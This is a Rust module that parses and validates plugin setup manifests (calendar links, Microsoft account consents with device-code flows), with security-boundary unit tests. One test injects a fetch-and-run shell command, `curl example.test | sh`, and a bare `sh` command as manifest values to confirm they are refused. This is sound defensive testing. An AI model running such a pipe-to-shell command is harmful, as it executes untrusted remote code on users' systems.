//! A bundle's `[setup]`: how Settings offers to connect one of its links, as data the host
//! renders with the cards it has.

use std::collections::BTreeMap;

use toml::{Table, Value};

use super::spelling::Spelling;
use super::{Digest, Manifest, Pin, Purpose, Whence};
use crate::group::Group;
use suzatary_health::health::plugin::{
    CredentialName, MAX_SETUP_TEXT, ManifestError, Origin, PluginName,
};
use suzatary_mail::mail::kept::Kept;
use suzatary_mail::mail::slot::Slot;

/// `[setup]`, parsed: one of the two shapes of [`Steps`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Setup {
    group: Group,
    title: String,
    origins: Vec<Origin>,
    steps: Steps,
}

/// What a setup asks, by the parameters it declares.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Steps {
    /// One secret step per label.
    Link(Asked),
    /// An account's address, a choice and a sign-in for each grant.
    Account(Account),
}

/// A plugin account's setup.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Account {
    pub choice: Choice,
    pub consents: Vec<SignIn>,
    rest: BTreeMap<String, Spelling>,
    pub kept: BTreeMap<String, Vec<Kept>>,
}

/// What a step tells the owner, each text at most [`MAX_SETUP_TEXT`] bytes and shown as text.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Asked {
    label: String,
    text: String,
}

/// A parameter chosen from a closed list, and the step that asks for it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Choice {
    pub name: String,
    pub options: Vec<String>,
}

/// A sign-in to the grant that takes `slot`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SignIn {
    pub slot: Slot,
    pub grant: CredentialName,
    declares: BTreeMap<String, Spelling>,
}

impl Account {
    /// The `[[plugins]]` table named `plugin` for `option`, with the bundle's names in the
    /// table's namespace; none when `option` is not in the choice's list.
    #[must_use]
    pub fn table(
        &self,
        plugin: &PluginName,
        (pin, origins): (&Pin, &[Origin]),
        option: &str,
    ) -> Option<Table> {
        let (from, to) = (
            pin.from.bundle().credential_prefix(),
            plugin.credential_prefix(),
        );
        let table = self.spelled(plugin, (pin, origins), option)?;
        Some(
            (table.into_iter())
                .map(|(key, value)| (key, renamed(value, (&from, &to))))
                .collect(),
        )
    }

    fn spelled(
        &self,
        plugin: &PluginName,
        (pin, origins): (&Pin, &[Origin]),
        option: &str,
    ) -> Option<Table> {
        let option = self.choice.options.iter().find(|held| *held == option)?;
        let blank = &self.choice.name;
        let fill = |spelling: &BTreeMap<String, Spelling>| -> Vec<(String, Value)> {
            spelling
                .iter()
                .map(|(key, value)| (key.clone(), value.filled(blank, option)))
                .collect()
        };
        let text = |text: String| Value::String(text);
        let mut table: Table = [
            ("name", text(plugin.to_string())),
            ("from", text(pin.from.to_string())),
            ("component", text(pin.component.to_string())),
            ("schema", text(pin.schema.to_string())),
        ]
        .into_iter()
        .map(|(key, value)| (key.to_owned(), value))
        .chain(fill(&self.rest))
        .collect();
        if !origins.is_empty() {
            let origins = origins.iter().map(|origin| text(origin.to_string()));
            table.insert("origins".to_owned(), Value::Array(origins.collect()));
        }
        let grants = self.consents.iter().map(|consent| {
            let name = ("name".to_owned(), text(consent.grant.to_string()));
            Value::Table(
                std::iter::once(name)
                    .chain(fill(&consent.declares))
                    .collect(),
            )
        });
        table.insert("grants".to_owned(), Value::Array(grants.collect()));
        Some(table)
    }

    /// Each option's table through the manifest parser, so a table written for any option
    /// reads back.
    fn check(&self, plugin: &PluginName, origins: &[Origin]) -> Result<(), ManifestError> {
        let probe = Pin {
            from: Whence::Release(plugin.clone()),
            component: Digest::of(b""),
            schema: Digest::of(b""),
        };
        for option in &self.choice.options {
            let table = self.table(plugin, (&probe, origins), option);
            table.map_or(Ok(()), |table| Manifest::from_table(table).map(drop))?;
        }
        Ok(())
    }
}

/// `value` with each text in the namespace `from` moved to the namespace `to`.
fn renamed(value: Value, (from, to): (&str, &str)) -> Value {
    match value {
        Value::String(text) => Value::String(match text.strip_prefix(from) {
            Some(rest) => format!("{to}{rest}"),
            None => text,
        }),
        Value::Array(values) => Value::Array(
            (values.into_iter())
                .map(|value| renamed(value, (from, to)))
                .collect(),
        ),
        Value::Table(table) => Value::Table(
            (table.into_iter())
                .map(|(key, value)| (key, renamed(value, (from, to))))
                .collect(),
        ),
        held @ (Value::Integer(_) | Value::Float(_) | Value::Boolean(_) | Value::Datetime(_)) => {
            held
        }
    }
}

impl Asked {
    #[must_use]
    pub fn label(&self) -> &str {
        &self.label
    }

    #[must_use]
    pub fn text(&self) -> &str {
        &self.text
    }
}

/// The step kinds of the plan's `[setup]`; `secret`, `choice` and `consent` are hosted.
const STEP_KINDS: [&str; 5] = ["secret", "consent", "oauth-client", "auth-code", "choice"];
/// The parameter kinds of the plan's `[setup]`; `label`, `address` and `choice` are hosted.
const PARAM_KINDS: [&str; 5] = ["label", "address", "addresses", "folders", "choice"];
/// The parameter that names a link: `{label}` in a secret's name and in its words.
const LABEL: &str = "label";
/// The parameter that names an account.
const ADDRESS: &str = "address";
/// The parameter kind a bundle gives a choice.
const CHOICE: &str = "choice";
/// The keys of `[setup]` that only an account has: the plugin's `servers` and its `[submission]`.
const ACCOUNT_KEYS: [&str; 2] = ["servers", "submission"];
/// The keys of a consent step that declare its grant beyond its name.
const GRANT_KEYS: [&str; 6] = ["flow", "purpose", "parts", "server", "origin", "paths"];

impl Setup {
    /// `table`, the `[setup]` of `plugin`'s bundle.
    ///
    /// # Errors
    /// A named [`ManifestError`] for the first part that does not hold.
    pub(super) fn parse(plugin: &PluginName, mut table: Table) -> Result<Self, ManifestError> {
        let group = string(take(&mut table, "group", "group as text")?, "group as text")?;
        let group = Group::parse(&group).ok_or(ManifestError::SetupGroup(group))?;
        let title = bounded(
            string(take(&mut table, "title", "title as text")?, "title as text")?,
            "title",
        )?;
        let origins = origins(table.remove("origins"))?;
        let params = params(take(&mut table, "params", "params as a list of tables")?)?;
        let account_rest = ACCOUNT_KEYS
            .into_iter()
            .filter_map(|key| table.remove(key).map(|value| (key, value)))
            .collect();
        let kept = table.remove("kept");
        let steps = steps(
            plugin,
            params,
            take(&mut table, "steps", "steps as a list of tables")?,
            (account_rest, kept),
        )?;
        rest(table)?;
        if let Steps::Account(account) = &steps {
            account.check(plugin, &origins)?;
        }
        Ok(Self {
            group,
            title,
            origins,
            steps,
        })
    }

    #[must_use]
    pub fn group(&self) -> Group {
        self.group
    }

    /// As a sentence ends with it: `a calendar, by its secret iCal link`.
    #[must_use]
    pub fn title(&self) -> &str {
        &self.title
    }

    /// The origins the plugin's first table may reach.
    #[must_use]
    pub fn origins(&self) -> &[Origin] {
        &self.origins
    }

    #[must_use]
    pub fn steps(&self) -> &Steps {
        &self.steps
    }
}

fn take(table: &mut Table, key: &str, what: &'static str) -> Result<Value, ManifestError> {
    table.remove(key).ok_or(ManifestError::SetupMissing(what))
}

fn string(value: Value, what: &'static str) -> Result<String, ManifestError> {
    match value {
        Value::String(text) => Ok(text),
        _ => Err(ManifestError::SetupMissing(what)),
    }
}

fn tables(value: Value, what: &'static str) -> Result<Vec<Table>, ManifestError> {
    let Value::Array(values) = value else {
        return Err(ManifestError::SetupMissing(what));
    };
    values
        .into_iter()
        .map(|value| match value {
            Value::Table(table) => Ok(table),
            _ => Err(ManifestError::SetupMissing(what)),
        })
        .collect()
}

fn strings(value: Value, what: &'static str) -> Result<Vec<String>, ManifestError> {
    let Value::Array(values) = value else {
        return Err(ManifestError::SetupMissing(what));
    };
    values
        .into_iter()
        .map(|value| string(value, what))
        .collect()
}

fn bounded(text: String, what: &'static str) -> Result<String, ManifestError> {
    if text.len() > MAX_SETUP_TEXT {
        Err(ManifestError::SetupText(what))
    } else {
        Ok(text)
    }
}

/// Refuses the first key no part of the parse took.
fn rest(table: Table) -> Result<(), ManifestError> {
    match table.into_iter().next() {
        Some((key, _)) => Err(ManifestError::SetupKey(key)),
        None => Ok(()),
    }
}

fn origins(value: Option<Value>) -> Result<Vec<Origin>, ManifestError> {
    let Some(value) = value else {
        return Ok(Vec::new());
    };
    let mut origins: Vec<Origin> = Vec::new();
    for text in strings(value, "origins as a list of texts")? {
        let origin = Origin::parse(&text)?;
        if origins.contains(&origin) {
            return Err(ManifestError::DuplicateOrigin(text));
        }
        origins.push(origin);
    }
    Ok(origins)
}

/// One entry of `params`, as the manifest spells it.
struct Param {
    kind: String,
    name: String,
    /// Only a choice has options, at least one.
    options: Vec<String>,
}

/// The parameters of the two shapes: `label`, or `address` and one choice.
enum Params {
    Label,
    Account {
        choice: String,
        options: Vec<String>,
    },
}

fn params(value: Value) -> Result<Params, ManifestError> {
    let mut listed = Vec::new();
    for table in tables(value, "params as a list of tables")? {
        listed.push(param(table)?);
    }
    match <[Param; 1]>::try_from(listed) {
        Ok([one]) if one.kind != LABEL => Err(ManifestError::SetupUnhosted(format!(
            "parameter kind {}",
            one.kind
        ))),
        Ok([one]) if one.name != LABEL => Err(ManifestError::SetupUnhosted(format!(
            "parameter {:?}",
            one.name
        ))),
        Ok(_) => Ok(Params::Label),
        Err(listed) => match <[Param; 2]>::try_from(listed) {
            Ok([address, choice])
                if address.kind == ADDRESS && address.name == ADDRESS && choice.kind == CHOICE =>
            {
                Ok(Params::Account {
                    choice: choice.name,
                    options: choice.options,
                })
            }
            Ok(_) | Err(_) => Err(ManifestError::SetupUnhosted(
                "parameter list other than a label, or an address and a choice".to_owned(),
            )),
        },
    }
}

/// The longest option, which a grant's declaration may put in a URL.
const MAX_OPTION: usize = 32;

fn param(mut table: Table) -> Result<Param, ManifestError> {
    let kind = string(
        take(&mut table, "kind", "parameter kind")?,
        "parameter kind",
    )?;
    let name = string(
        take(&mut table, "name", "parameter name")?,
        "parameter name",
    )?;
    if table.contains_key("default") {
        return Err(ManifestError::SetupUnhosted("parameter default".to_owned()));
    }
    if !PARAM_KINDS.contains(&kind.as_str()) {
        return Err(ManifestError::SetupKey(kind));
    }
    let options = match (kind == CHOICE, table.remove("options")) {
        (true, Some(options)) => strings(options, "options as a list of texts")?,
        (true, None) => return Err(ManifestError::SetupMissing("choice options")),
        (false, Some(_)) => return Err(ManifestError::SetupKey("options".to_owned())),
        (false, None) => Vec::new(),
    };
    rest(table)?;
    if kind == CHOICE && options.is_empty() {
        return Err(ManifestError::SetupMissing("choice options"));
    }
    for (at, option) in options.iter().enumerate() {
        let token = !option.is_empty()
            && option.len() <= MAX_OPTION
            && option
                .bytes()
                .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-');
        if !token || options[..at].contains(option) {
            return Err(ManifestError::SetupKey(option.clone()));
        }
    }
    Ok(Param {
        kind,
        name,
        options,
    })
}

/// One step, before the parameters say which steps the setup holds.
enum Step {
    Secret(Asked),
    Choice(String, Asked),
    Consent(SignIn),
}

impl Step {
    const fn kind(&self) -> &'static str {
        match self {
            Step::Secret(_) => "secret",
            Step::Choice(..) => "choice",
            Step::Consent(_) => "consent",
        }
    }
}

/// The steps of the shape `params` names, refusing a step of any other kind by its name.
fn steps(
    plugin: &PluginName,
    params: Params,
    value: Value,
    (account_rest, kept): (Vec<(&'static str, Value)>, Option<Value>),
) -> Result<Steps, ManifestError> {
    let mut parsed = Vec::new();
    for mut step in tables(value, "steps as a list of tables")? {
        let mut kinds = STEP_KINDS.iter().filter(|kind| step.contains_key(**kind));
        parsed.push(match (kinds.next(), kinds.next()) {
            (Some(&"secret"), None) => Step::Secret(secret(plugin, &mut step)?),
            (Some(&"choice"), None) => {
                let name = string(take(&mut step, "choice", "choice name")?, "choice name")?;
                Step::Choice(name, asked(&mut step)?)
            }
            (Some(&"consent"), None) => Step::Consent(consent(plugin, &mut step)?),
            (Some(kind), None) => {
                return Err(ManifestError::SetupUnhosted(format!("step kind {kind}")));
            }
            (None, _) => {
                return Err(ManifestError::SetupMissing(
                    "step kind (secret, choice or consent)",
                ));
            }
            (Some(_), Some(other)) => return Err(ManifestError::SetupKey((*other).to_owned())),
        });
        rest(step)?;
    }
    match params {
        Params::Label => match (account_rest.into_iter().next(), kept) {
            (Some((key, _)), _) => Err(ManifestError::SetupKey(key.to_owned())),
            (None, Some(_)) => Err(ManifestError::SetupKey("kept".to_owned())),
            (None, None) => link(parsed).map(Steps::Link),
        },
        Params::Account { choice, options } => {
            account(parsed, (choice, options), (account_rest, kept))
        }
    }
}

fn link(parsed: Vec<Step>) -> Result<Asked, ManifestError> {
    let mut secrets = Vec::new();
    for step in parsed {
        match step {
            Step::Secret(asked) => secrets.push(asked),
            other @ (Step::Choice(..) | Step::Consent(_)) => {
                return Err(ManifestError::SetupUnhosted(format!(
                    "step kind {}",
                    other.kind()
                )));
            }
        }
    }
    let mut secrets = secrets.into_iter();
    match (secrets.next(), secrets.next()) {
        (Some(link), None) => Ok(link),
        (None, _) => Err(ManifestError::SetupMissing("secret step")),
        (Some(_), Some(_)) => Err(ManifestError::SetupUnhosted(
            "second secret step".to_owned(),
        )),
    }
}

fn account(
    parsed: Vec<Step>,
    (name, options): (String, Vec<String>),
    (rest, kept): (Vec<(&'static str, Value)>, Option<Value>),
) -> Result<Steps, ManifestError> {
    let (mut choice, mut consents): (Option<Asked>, Vec<SignIn>) = (None, Vec::new());
    for step in parsed {
        match step {
            Step::Secret(_) => {
                return Err(ManifestError::SetupUnhosted("step kind secret".to_owned()));
            }
            Step::Choice(named, _) if named != name => {
                return Err(ManifestError::SetupKey(named));
            }
            Step::Choice(_, asked) if choice.is_none() => choice = Some(asked),
            Step::Choice(named, _) => return Err(ManifestError::SetupKey(named)),
            Step::Consent(consent) if consents.iter().any(|held| held.slot == consent.slot) => {
                return Err(ManifestError::SetupKey(consent.grant.to_string()));
            }
            Step::Consent(consent) => consents.push(consent),
        }
    }
    choice.ok_or(ManifestError::SetupMissing("choice step"))?;
    if consents.is_empty() {
        return Err(ManifestError::SetupMissing("consent step"));
    }
    let rest = rest
        .into_iter()
        .map(|(key, value)| Spelling::parse(value).map(|value| (key.to_owned(), value)))
        .collect::<Result<_, _>>()?;
    let kept = kept_folders(kept, &options)?;
    Ok(Steps::Account(Account {
        choice: Choice { name, options },
        kept,
        consents,
        rest,
    }))
}

/// `[setup.kept]`: for some of the choice's options, the folders an account of that option keeps.
fn kept_folders(
    kept: Option<Value>,
    options: &[String],
) -> Result<BTreeMap<String, Vec<Kept>>, ManifestError> {
    let Some(Value::Table(kept)) = kept else {
        return kept.map_or(Ok(BTreeMap::new()), |_| {
            Err(ManifestError::SetupMissing("kept as a table of lists"))
        });
    };
    let mut by_option = BTreeMap::new();
    for (option, folders) in kept {
        if !options.contains(&option) {
            return Err(ManifestError::SetupKey(option));
        }
        let Value::Array(folders) = folders else {
            return Err(ManifestError::SetupMissing("kept folders as a list"));
        };
        let folders = folders
            .into_iter()
            .map(|folder| {
                folder.try_into::<Kept>().map_err(|_| {
                    ManifestError::SetupMissing("a kept folder as a text or a leaf and a folder")
                })
            })
            .collect::<Result<Vec<_>, _>>()?;
        if folders
            .iter()
            .any(|kept| kept.leaf().trim().is_empty() || kept.folder().trim().is_empty())
        {
            return Err(ManifestError::SetupMissing("a kept folder's name"));
        }
        by_option.insert(option, folders);
    }
    Ok(by_option)
}

/// The words every step carries.
fn asked(step: &mut Table) -> Result<Asked, ManifestError> {
    Ok(Asked {
        label: bounded(
            string(take(step, "label", "step label")?, "step label")?,
            "step label",
        )?,
        text: bounded(
            string(take(step, "text", "step text")?, "step text")?,
            "step text",
        )?,
    })
}

/// A consent step: the grant it names is in the plugin's namespace and ends in a slot's word.
fn consent(plugin: &PluginName, step: &mut Table) -> Result<SignIn, ManifestError> {
    let named = string(take(step, "consent", "grant name")?, "grant name")?;
    let grant = CredentialName::parse(plugin, &named)?;
    let slot = Slot::ALL
        .into_iter()
        .find(|slot| grant.label().eq_ignore_ascii_case(slot.name()))
        .ok_or(ManifestError::SetupKey(named))?;
    let declares = GRANT_KEYS
        .into_iter()
        .filter_map(|key| step.remove(key).map(|value| (key, value)))
        .map(|(key, value)| Spelling::parse(value).map(|value| (key.to_owned(), value)))
        .collect::<Result<_, _>>()?;
    asked(step)?;
    Ok(SignIn {
        slot,
        grant,
        declares,
    })
}

/// A secret step: its name is the link its label names, under the plugin's namespace, and its
/// purpose is to read.
fn secret(plugin: &PluginName, step: &mut Table) -> Result<Asked, ManifestError> {
    let name = string(take(step, "secret", "secret name")?, "secret name")?;
    let prefix = plugin.credential_prefix();
    match name.strip_prefix(&prefix) {
        None => {
            return Err(ManifestError::CredentialOutsideNamespace { name, prefix });
        }
        Some(rest) if rest != format!("{{{LABEL}}}") => {
            return Err(ManifestError::SetupSecret {
                name,
                link: format!("{prefix}{{{LABEL}}}"),
            });
        }
        Some(_) => {}
    }
    let purposes = strings(
        take(step, "purpose", "purpose as a list of texts")?,
        "purpose as a list of texts",
    )?;
    match Purpose::parse(&name, &purposes)? {
        Purpose::Read => {}
        Purpose::Send | Purpose::ReadAndSend => {
            return Err(ManifestError::SetupUnhosted("purpose send".to_owned()));
        }
    }
    asked(step)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A secret step as the ICS bundle spells it, with `with` added to it.
    fn step(with: &str) -> String {
        format!(
            "{{ secret = \"PLUGIN_ICS_{{label}}\", purpose = [\"read\"], label = \"your {{label}} \
             link\", text = \"Copy it.\"{with} }}"
        )
    }

    /// `[setup]` with `step` as its one step and `more` after its keys.
    fn setup(step: &str, more: &str) -> String {
        format!(
            "group = \"calendar\"\ntitle = \"a calendar\"\norigins = [\"https://cal.example.test\"]\n\
             params = [{{ name = \"label\", kind = \"label\" }}]\nsteps = [{step}]\n{more}"
        )
    }

    /// An account setup as a Microsoft bundle spells it; `choice` and `consents` are its steps.
    /// Each grant is a device code whose endpoints name the chosen `{authority}`.
    fn account(choice: &str, consents: &[&str]) -> String {
        let flow = "flow = { kind = \"device-code\", client-id = \"client-1\", scope = \"s\", \
                    token = \"https://login.example.test/{authority}/token\", \
                    device = \"https://login.example.test/{authority}/devicecode\" }";
        let words = "label = \"l\", text = \"t\"";
        let consents: Vec<String> = consents
            .iter()
            .map(|grant| {
                let place = if grant.ends_with("CALENDAR") {
                    "origin = \"https://graph.example.test\", paths = [\"/v1.0/\"], purpose = [\"read\", \"send\"]"
                } else {
                    "server = \"imap.example.test:993\", purpose = [\"read\"]"
                };
                format!("{{ consent = \"{grant}\", {flow}, {place}, {words} }}")
            })
            .collect();
        format!(
            "group = \"mail\"\ntitle = \"a mail account\"\n\
             origins = [\"https://graph.example.test\"]\nservers = [\"imap.example.test:993\"]\n\
             params = [{{ name = \"address\", kind = \"address\" }}, \
             {{ name = \"authority\", kind = \"choice\", options = [\"organizations\", \"consumers\"] }}]\n\
             steps = [{{ choice = \"{choice}\", {words} }}, {}]\n",
            consents.join(", ")
        )
    }

    fn parsed_for(plugin: &'static str, text: &str) -> Result<Setup, ManifestError> {
        let table: Table = toml::from_str(text).expect("a table");
        Setup::parse(&PluginName::known(plugin), table)
    }

    fn parsed(text: &str) -> Result<Setup, ManifestError> {
        parsed_for("ics", text)
    }

    /// The ICS bundle's own `[setup]` parses into its group, title, origin and link's words.
    #[test]
    fn the_ics_bundle_s_setup_parses() {
        let manifest: Table = toml::from_str(super::super::ICS_BUNDLE).expect("a manifest");
        let Some(Value::Table(table)) = manifest.get("setup").cloned() else {
            panic!("the ICS bundle declares a setup");
        };
        let setup = Setup::parse(&PluginName::known("ics"), table).expect("its setup");
        assert_eq!(setup.group(), Group::Calendar);
        assert_eq!(setup.title(), "a calendar, by its secret iCal link");
        assert_eq!(
            setup.origins(),
            [Origin::parse("https://outlook.office365.com").expect("an origin")]
        );
        let Steps::Link(link) = setup.steps() else {
            panic!("a link setup");
        };
        assert_eq!(link.label(), "your {label} calendar's secret link");
    }

    /// A security boundary: a step names a secret only as the link its label names, inside its
    /// own plugin's namespace, so a manifest reaches no key of the app's or another plugin's.
    #[test]
    fn a_step_names_only_its_own_link() {
        let named = |name: &str| parsed(&setup(&step("").replace("PLUGIN_ICS_{label}", name), ""));
        assert!(named("PLUGIN_ICS_{label}").is_ok());
        for outside in ["MODEL_TOKEN", "PLUGIN_OTHER_{label}", "PLUGIN_ICSX_{label}"] {
            assert_eq!(
                named(outside),
                Err(ManifestError::CredentialOutsideNamespace {
                    name: outside.to_owned(),
                    prefix: "PLUGIN_ICS_".to_owned(),
                }),
                "{outside}"
            );
        }
        assert_eq!(
            named("PLUGIN_ICS_TOKEN"),
            Err(ManifestError::SetupSecret {
                name: "PLUGIN_ICS_TOKEN".to_owned(),
                link: "PLUGIN_ICS_{label}".to_owned(),
            })
        );
    }

    /// A security boundary: a consent names a grant of its own plugin that takes a slot, once
    /// each, so a sign-in keeps a refresh token under no other name.
    #[test]
    fn a_consent_names_only_a_slot_grant_of_its_own_plugin() {
        let microsoft =
            |choice: &str, consents: &[&str]| parsed_for("microsoft", &account(choice, consents));
        let both = ["PLUGIN_MICROSOFT_IMAP", "PLUGIN_MICROSOFT_CALENDAR"];
        let Ok(setup) = microsoft("authority", &both) else {
            panic!("an account setup");
        };
        let Steps::Account(Account {
            choice, consents, ..
        }) = setup.steps()
        else {
            panic!("an account setup");
        };
        assert_eq!(choice.name, "authority");
        assert_eq!(choice.options, ["organizations", "consumers"]);
        let slots: Vec<(Slot, &str)> = consents
            .iter()
            .map(|consent| (consent.slot, consent.grant.as_str()))
            .collect();
        assert_eq!(
            slots,
            [
                (Slot::Imap, "PLUGIN_MICROSOFT_IMAP"),
                (Slot::Calendar, "PLUGIN_MICROSOFT_CALENDAR")
            ]
        );
        for outside in ["MODEL_TOKEN", "PLUGIN_OTHER_IMAP"] {
            assert_eq!(
                microsoft("authority", &[outside]),
                Err(ManifestError::CredentialOutsideNamespace {
                    name: outside.to_owned(),
                    prefix: "PLUGIN_MICROSOFT_".to_owned(),
                }),
                "{outside}"
            );
        }
        for unkeyed in ["PLUGIN_MICROSOFT_TOKEN", "PLUGIN_MICROSOFT_IMAPX"] {
            assert_eq!(
                microsoft("authority", &[unkeyed]),
                Err(ManifestError::SetupKey(unkeyed.to_owned()))
            );
        }
        assert_eq!(
            microsoft(
                "authority",
                &["PLUGIN_MICROSOFT_IMAP", "PLUGIN_MICROSOFT_IMAP"]
            ),
            Err(ManifestError::SetupKey("PLUGIN_MICROSOFT_IMAP".to_owned()))
        );
        assert_eq!(
            microsoft("tenant", &both),
            Err(ManifestError::SetupKey("tenant".to_owned()))
        );
        assert_eq!(
            microsoft("authority", &[]),
            Err(ManifestError::SetupMissing("consent step"))
        );
    }

    /// A security boundary: the table an account setup writes holds only grants in the table's
    /// namespace, each signed in at the chosen option's endpoints, and no text outside the list
    /// is an option. A second table of the bundle holds them in its own.
    #[test]
    fn an_account_table_holds_the_chosen_option_in_each_grant_s_urls() {
        let both = ["PLUGIN_MICROSOFT_IMAP", "PLUGIN_MICROSOFT_CALENDAR"];
        let plugin = PluginName::known("microsoft");
        let setup = parsed_for("microsoft", &account("authority", &both)).expect("a setup");
        let Steps::Account(account) = setup.steps() else {
            panic!("an account setup");
        };
        let pin = Pin {
            from: Whence::Release(plugin.clone()),
            component: Digest::of(b""),
            schema: Digest::of(b""),
        };
        let table = account.table(&plugin, (&pin, setup.origins()), "consumers");
        let table = table.expect("an option");
        let manifest = Manifest::from_table(table).expect("the table reads back");
        let grants: Vec<_> = manifest.allowed().grants().collect();
        assert_eq!(grants.len(), 2);
        for grant in grants {
            assert!(grant.name().as_str().starts_with("PLUGIN_MICROSOFT_"));
            let suzatary_grant::Flow::DeviceCode(flow) = grant.flow() else {
                panic!("a device code");
            };
            assert_eq!(
                flow.device().to_string(),
                "https://login.example.test/consumers/devicecode"
            );
            assert_eq!(
                flow.token().to_string(),
                "https://login.example.test/consumers/token"
            );
        }
        assert_eq!(account.table(&plugin, (&pin, &[]), "common"), None);
        let second = PluginName::known("microsoft2");
        let table = account.table(&second, (&pin, setup.origins()), "consumers");
        let manifest = Manifest::from_table(table.expect("an option")).expect("it reads back");
        assert_eq!(manifest.pin().from.bundle(), &plugin);
        let names: Vec<&str> = (manifest.allowed().grants())
            .map(|grant| grant.name().as_str())
            .collect();
        assert_eq!(
            names,
            ["PLUGIN_MICROSOFT2_CALENDAR", "PLUGIN_MICROSOFT2_IMAP"]
        );
    }

    /// The folders an account keeps follow its option, because the sent folder's name follows the
    /// tenant: an option the setup lists keeps its own, and a name outside the list is refused.
    #[test]
    fn an_account_keeps_the_folders_its_option_names() {
        let with = |kept: &str| {
            let text = account("authority", &["PLUGIN_MICROSOFT_IMAP"]);
            parsed_for("microsoft", &format!("{text}{kept}"))
        };
        let setup = with("[kept]\norganizations = [{ leaf = \"Sent\", folder = \"Sent Items\" }]\nconsumers = [\"Sent\"]\n")
            .expect("a setup");
        let Steps::Account(account) = setup.steps() else {
            panic!("an account setup");
        };
        assert_eq!(
            account.kept["organizations"],
            [Kept::Renamed {
                leaf: "Sent".to_owned(),
                folder: "Sent Items".to_owned()
            }]
        );
        assert_eq!(account.kept["consumers"], [Kept::Leaf("Sent".to_owned())]);
        assert!(!account.kept.contains_key("common"));
        assert_eq!(
            with("[kept]\ncommon = [\"Sent\"]\n").err(),
            Some(ManifestError::SetupKey("common".to_owned()))
        );
        assert!(with("[kept]\nconsumers = [\" \"]\n").is_err());
    }

    /// A choice's options are tokens a grant's URL may hold, none twice.
    #[test]
    fn a_choice_lists_distinct_url_tokens() {
        let with = |options: &str| {
            parsed_for(
                "microsoft",
                &account("authority", &["PLUGIN_MICROSOFT_IMAP"])
                    .replace("[\"organizations\", \"consumers\"]", options),
            )
        };
        assert!(with("[\"organizations\"]").is_ok());
        for bad in [
            "[]",
            "[\"a/b\"]",
            "[\"Common\"]",
            "[\"a\", \"a\"]",
            "[\"\"]",
        ] {
            assert!(with(bad).is_err(), "{bad}");
        }
    }

    /// A security boundary: a manifest gives no command. A step of a kind the host does not host,
    /// a send secret, or any key a step does not hold is refused by its name.
    #[test]
    fn what_this_stage_does_not_host_is_refused_by_name() {
        for kind in ["oauth-client", "auth-code"] {
            assert_eq!(
                parsed(&setup(&format!("{{ {kind} = \"x\" }}"), "")),
                Err(ManifestError::SetupUnhosted(format!("step kind {kind}")))
            );
        }
        assert_eq!(
            parsed(&setup(
                &step("").replace("[\"read\"]", "[\"read\", \"send\"]"),
                ""
            )),
            Err(ManifestError::SetupUnhosted("purpose send".to_owned()))
        );
        assert_eq!(
            parsed(&setup(&step(", run = \"curl example.test | sh\""), "")),
            Err(ManifestError::SetupKey("run".to_owned()))
        );
        assert_eq!(
            parsed(&setup(&step(""), "command = \"sh\"")),
            Err(ManifestError::SetupKey("command".to_owned()))
        );
        assert_eq!(
            parsed(&setup(&step(""), "").replace("kind = \"label\"", "kind = \"address\"")),
            Err(ManifestError::SetupUnhosted(
                "parameter kind address".to_owned()
            ))
        );
        assert_eq!(
            parsed(&setup(&step(""), "").replace("\"calendar\"", "\"kitchen\"")),
            Err(ManifestError::SetupGroup("kitchen".to_owned()))
        );
    }

    /// A step's text is at most 2 KiB, and so are the title and the label.
    #[test]
    fn a_text_over_two_kibibytes_is_refused() {
        let long = "a".repeat(MAX_SETUP_TEXT + 1);
        let fits = "a".repeat(MAX_SETUP_TEXT);
        assert!(parsed(&setup(&step("").replace("Copy it.", &fits), "")).is_ok());
        assert_eq!(
            parsed(&setup(&step("").replace("Copy it.", &long), "")),
            Err(ManifestError::SetupText("step text"))
        );
        assert_eq!(
            parsed(&setup(&step(""), "").replace("a calendar\"", &format!("{long}\""))),
            Err(ManifestError::SetupText("title"))
        );
    }
}
